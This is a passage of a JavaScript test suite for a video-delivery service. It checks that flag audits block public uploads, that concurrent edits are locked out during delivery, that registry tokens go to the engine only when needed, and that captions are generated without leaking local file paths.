  path.join(svc.settings.resolveRepo("example-org/demo-app"), ".ditto", "videos", slug);
const workDirOf = (svc, slug = "launch") => path.join(svc.workRoot, "example-org", "demo-app", slug);

test("a visibility flip during delivery cannot get a public cut past the gate", async (t) => {
  for (const [from, to] of [
    ["private", "public"],
    ["public", "private"],
  ]) {
    const requests = [];
    const qaStarted = deferred();
    const release = deferred();
    const seen = [];
    const engine = fakeEngine({
      qa: async ({ manifest }) => {
        // qa audits a private copy of video.json, not the live file.
        assert.notEqual(manifest, path.join(projectDirOf(svc), "video.json"));
        seen.push(JSON.parse(fs.readFileSync(manifest, "utf8")).visibility);
        qaStarted.resolve();
        await release.promise;
        return { flagAudit: FAILING_AUDIT };
      },
      manifestPatch: async () => ({ ok: true, errors: [] }),
      sceneCompile: async () => ({ file: path.join(projectDirOf(svc), "scenes", "s1.ts") }),
    });
    const { svc } = await service(t, { engine, fetchImpl: libraryFetch(requests) });
    svc.setCredentials({ token: TOKEN, apiBase: "https://api.heyditto.ai" });
    writeManifest(svc, { output: "launch.mp4", visibility: from, flags: ["beta_flag"], scenes: [] });
    seedCut(svc);

    const started = await svc.call("video_deliver", { slug: "launch", title: "Launch" });
    assert.equal(structured(started).state, "running");
    await qaStarted.promise;
    // An agent's edit of the same video is refused while the delivery runs.
    for (const [tool, args] of [
      ["video_manifest_update", { jsonPatch: [{ op: "replace", path: "/visibility", value: to }] }],
      ["video_scene_write", { scene: "s1", steps: [{ do: "wait", ms: 1 }] }],
    ]) {
      const busy = await svc.call(tool, { slug: "launch", ...args });
      assert.equal(busy.isError, true, tool);
      assert.match(JSON.stringify(busy), /video_project_busy/, tool);
    }
    assert.equal(engine.calls.filter((c) => c.op === "manifestPatch" || c.op === "sceneCompile").length, 0);
    // An edit from outside Desktop lands on disk but not in this delivery.
    writeManifest(svc, { output: "launch.mp4", visibility: to, flags: ["beta_flag"], scenes: [] });
    release.resolve();
    const done = await settle(svc, started);

    assert.deepEqual(seen, [from]);
    if (from === "public") {
      assert.equal(done.code ?? done.error?.code, "video_flag_audit_failed");
      assert.equal(requests.length, 0, "nothing uploads");
    } else {
      assert.equal(done.state, "succeeded", JSON.stringify(done));
      assert.equal(done.visibility, "private");
      assert.ok(requests.length > 0);
      for (const r of requests) assert.equal(r.metadata.visibility, "private", r.path);
    }
    // The snapshot copy is gone, and edits work again once delivery ends.
    assert.deepEqual(
      fs.readdirSync(projectDirOf(svc)).filter((f) => f.includes("snapshot")),
      [],
    );
    const patched = structured(
      await svc.call("video_manifest_update", { slug: "launch", jsonPatch: [{ op: "replace", path: "/visibility", value: to }] }),
    );
    assert.equal(patched.ok, true);
  }
});

test("the registry token follows the engine: recorded flags and unknown sources read the Ditto registry", async (t) => {
  const engine = fakeEngine({ qa: async () => ({ flagAudit: FAILING_AUDIT }) });
  const { svc } = await service(t, { engine });
  svc.setCredentials({ token: TOKEN, apiBase: "https://api.heyditto.ai" });
  const qaEnv = async () => {
    structured(await svc.call("video_cut_qa", { slug: "launch" }));
    return engine.calls.filter((c) => c.op === "qa").at(-1).ctx.extraEnv?.DITTO_TOKEN;
  };

  // No flags block and no recorded flags: no registry read, no token.
  writeManifest(svc, { output: "launch.mp4", scenes: [{ name: "s1" }] });
  assert.equal(await qaEnv(), undefined);

  // A recorded scene turned a flag on: the engine reads the Ditto registry.
  const rec = path.join(workDirOf(svc), "rec", "s1");
  fs.mkdirSync(rec, { recursive: true });
  fs.writeFileSync(path.join(rec, "events.json"), JSON.stringify([{ type: "flags", data: { flags: { beta_flag: true } } }]));
  assert.equal(await qaEnv(), TOKEN);
  // A flag turned off does not count.
  fs.writeFileSync(path.join(rec, "events.json"), JSON.stringify([{ type: "flags", data: { flags: { beta_flag: false } } }]));
  assert.equal(await qaEnv(), undefined);

  // An unrecognized source is ditto to the engine, so it gets the token;
  // GrowthBook and LaunchDarkly never do.
  writeManifest(svc, { output: "launch.mp4", flags: { used: ["x"], registry: { source: "weird" } }, scenes: [] });
  assert.equal(await qaEnv(), TOKEN);
  writeManifest(svc, { output: "launch.mp4", flags: { used: ["x"], registry: { source: "launchdarkly" } }, scenes: [] });
  assert.equal(await qaEnv(), undefined);
});

test("video_cut_qa still runs, without the token, when sign-out races the token refresh", async (t) => {
  const engine = fakeEngine({ qa: async () => ({ lufs: -16, overlaps: [], flagAudit: FAILING_AUDIT }) });
  const { svc } = await service(t, { engine });
  svc.setCredentials({ token: TOKEN, apiBase: "https://api.heyditto.ai" });
  svc.setCredentialRefresher(async () => {
    svc.setCredentials(null); // sign-out while the refresh is in flight
    throw new Error("signed out");
  });
  writeManifest(svc, { output: "launch.mp4", visibility: "public", flags: ["beta_flag"], scenes: [] });
  const result = await svc.call("video_cut_qa", { slug: "launch" });
  assert.notEqual(result.isError, true, JSON.stringify(result));
  const r = structured(result);
  assert.equal(r.lufs, -16);
  assert.equal(r.flagAudit.pass, false);
  assert.equal(engine.calls.find((c) => c.op === "qa").ctx.extraEnv, undefined);
});

test("the delivery's qa call is bounded by the quick-call timeout", async (t) => {
  const engine = fakeEngine({
    qa: (_options, { signal }) =>
      new Promise((_resolve, reject) => signal.addEventListener("abort", () => reject(new Error("aborted")))),
  });
  for (const visibility of ["public", "private"]) {
    const requests = [];
    const { svc } = await service(t, { engine, fetchImpl: libraryFetch(requests), quickCallMs: 50 });
    svc.setCredentials({ token: TOKEN, apiBase: "https://api.heyditto.ai" });
    writeManifest(svc, { output: "launch.mp4", visibility, flags: [], scenes: [] });
    seedCut(svc);
    const done = await settle(svc, await svc.call("video_deliver", { slug: "launch", title: "Launch" }));
    if (visibility === "public") {
      assert.equal(done.code ?? done.error?.code, "video_tool_timeout", JSON.stringify(done));
      assert.equal(requests.length, 0);
    } else {
      assert.equal(done.state, "succeeded", JSON.stringify(done));
      assert.match(done.flagAudit.issues[0], /took longer than/);
    }
  }
});

test("a public audit that throws keeps its error code and install hint", async (t) => {
  const toolError = Object.assign(new Error("uv is not installed"), {
    code: "video_tool_failed",
    install: "brew install uv",
  });
  const engine = fakeEngine({ qa: async () => Promise.reject(toolError) });
  const requests = [];
  const { svc } = await service(t, { engine, fetchImpl: libraryFetch(requests) });
  svc.setCredentials({ token: TOKEN, apiBase: "https://api.heyditto.ai" });
  writeManifest(svc, { output: "launch.mp4", visibility: "public", flags: [], scenes: [] });
  seedCut(svc);
  const refused = await settle(svc, await svc.call("video_deliver", { slug: "launch", title: "Launch" }));
  const error = refused.error ?? refused;
  assert.equal(error.code, "video_tool_failed", JSON.stringify(refused));
  assert.equal(error.install, "brew install uv");
  assert.match(error.message, /could not run: uv is not installed/);
  assert.equal(requests.length, 0);
});

test("a retry after a failed SRT upload never pairs the reused MP4 with a different audit", async (t) => {
  const uploads = [];
  let failSrt = true;
  const fetchImpl = async (_url, init) => {
    const body = JSON.parse(init.body);
    if (failSrt && body.path.endsWith(".srt")) return { ok: false, status: 503, json: async () => ({}) };
    uploads.push(body);
    return { ok: true, status: 201, json: async () => ({ id: `art-${uploads.length}` }) };
  };
  let audit = FAILING_AUDIT;
  const engine = fakeEngine({ qa: async () => ({ flagAudit: audit }) });
  const { svc } = await service(t, { engine, fetchImpl });
  svc.setCredentials({ token: TOKEN, apiBase: "https://api.heyditto.ai" });
  writeManifest(svc, { output: "launch.mp4", flags: ["beta_flag"], scenes: [] });
  seedCut(svc);
  const args = { slug: "launch", title: "Launch", thumbnail: false };
  const failed = await settle(svc, await svc.call("video_deliver", args));
  assert.equal(failed.state ?? "failed", "failed", JSON.stringify(failed));
  assert.deepEqual(uploads.map((u) => u.path), ["videos/launch/launch.mp4"]);

  // The registry changed before the retry: everything uploads again with the new audit.
  audit = PASSING_AUDIT;
  failSrt = false;
  const done = await settle(svc, await svc.call("video_deliver", args));
  assert.equal(done.state, "succeeded", JSON.stringify(done));
  const mp4 = uploads.filter((u) => u.path.endsWith(".mp4")).at(-1);
  const srt = uploads.find((u) => u.path.endsWith(".srt"));
  assert.equal(uploads.filter((u) => u.path.endsWith(".mp4")).length, 2);
  assert.deepEqual(mp4.metadata.flagAudit, srt.metadata.flagAudit);
  assert.equal(srt.metadata.flagAudit.pass, true);
  assert.equal(done.mp4ArtifactId, "art-2");

  // An unchanged audit (only its fetch time differs) reuses the MP4.
  uploads.length = 0;
  failSrt = true;
  audit = { ...FAILING_AUDIT, registry: { source: "ditto", fetchedAt: "a" } };
  await settle(svc, await svc.call("video_deliver", { ...args, title: "Again" }));
  failSrt = false;
  audit = { ...FAILING_AUDIT, registry: { source: "ditto", fetchedAt: "b" } };
  const again = await settle(svc, await svc.call("video_deliver", { ...args, title: "Again" }));
  assert.equal(again.state, "succeeded", JSON.stringify(again));
  assert.deepEqual(uploads.map((u) => u.path), ["videos/launch/launch.mp4", "videos/launch/launch.srt"]);
});

test("resolveXMediaPair returns confined MP4 + SRT (generating SRT on demand when absent) and omits raw host paths from cloud descriptor", async (t) => {
  const { buildVideoStudioXMediaItem } = require("../src/x-media-upload.cjs");
  let captionsGenerated = 0;
  const engine = fakeEngine({
    captions: async ({ work }) => {
      captionsGenerated++;
      const outPath = path.join(work, "out", "launch.srt");
      fs.writeFileSync(outPath, "1\n00:00:00,000 --> 00:00:02,000\nGenerated SRT.\n");
      return { srt: outPath, sizeBytes: 48, cueCount: 1 };
    },
  });
  const { svc } = await service(t, { engine });
  const outDir = path.join(svc.workRoot, "example-org", "demo-app", "launch", "out");
  fs.mkdirSync(outDir, { recursive: true });
  fs.writeFileSync(path.join(outDir, "launch.mp4"), Buffer.alloc(2048, 0x33));

  const { allowedRoots, localUploadItem, cloudDescriptor } = await buildVideoStudioXMediaItem(svc, {
    slug: "launch",
    languageCode: "en-US",
  });
  assert.equal(captionsGenerated, 1);
  assert.equal(allowedRoots.length, 1);
  assert.ok(localUploadItem.filePath.endsWith("launch.mp4"));
  assert.ok(localUploadItem.captionTrack.filePath.endsWith("launch.srt"));
  assert.equal(cloudDescriptor.fileName, "launch.mp4");
  assert.equal(cloudDescriptor.mimeType, "video/mp4");
  assert.equal(cloudDescriptor.sizeBytes, 2048);
  assert.equal(cloudDescriptor.origin, "video_studio");
  assert.equal(cloudDescriptor.captionTrack.fileName, "launch.srt");
  assert.equal(cloudDescriptor.captionTrack.languageCode, "EN");
  assert.equal(cloudDescriptor.captionTrack.origin, "video_studio");
  // Security proof: cloud-safe descriptor must never leak raw host filesystem paths.
  assert.equal(JSON.stringify(cloudDescriptor).includes(svc.workRoot), false);
});

test("resolveXMediaPair serializes concurrent caption generation for the same project workDir", async (t) => {
  let captionsStarted = 0;
  const started = deferred();
  const release = deferred();
  const engine = fakeEngine({
    captions: async ({ work }) => {
      captionsStarted++;
      started.resolve();
      await release.promise;
      const outPath = path.join(work, "out", "launch.srt");
      fs.writeFileSync(outPath, "1\n00:00:00,000 --> 00:00:02,000\nSerialized SRT.\n");
      return { srt: outPath, sizeBytes: 51, cueCount: 1 };
    },
  });
  const { svc } = await service(t, { engine });
  const outDir = path.join(svc.workRoot, "example-org", "demo-app", "launch", "out");
  fs.mkdirSync(outDir, { recursive: true });
  fs.writeFileSync(path.join(outDir, "launch.mp4"), Buffer.alloc(1024, 0x33));

  const p1 = svc.resolveXMediaPair({ slug: "launch", languageCode: "EN" });
  const p2 = svc.resolveXMediaPair({ slug: "launch", languageCode: "EN" });
  await started.promise;
  assert.equal(captionsStarted, 1, "concurrent callers must share one in-flight captions run");
  release.resolve();

  const [r1, r2] = await Promise.all([p1, p2]);
  assert.equal(captionsStarted, 1);
  assert.equal(r1.srtPath, r2.srtPath);
  assert.equal(r1.descriptor.captionTrack.sizeBytes, r2.descriptor.captionTrack.sizeBytes);
  assert.ok(r1.descriptor.captionTrack.sizeBytes > 0);
});
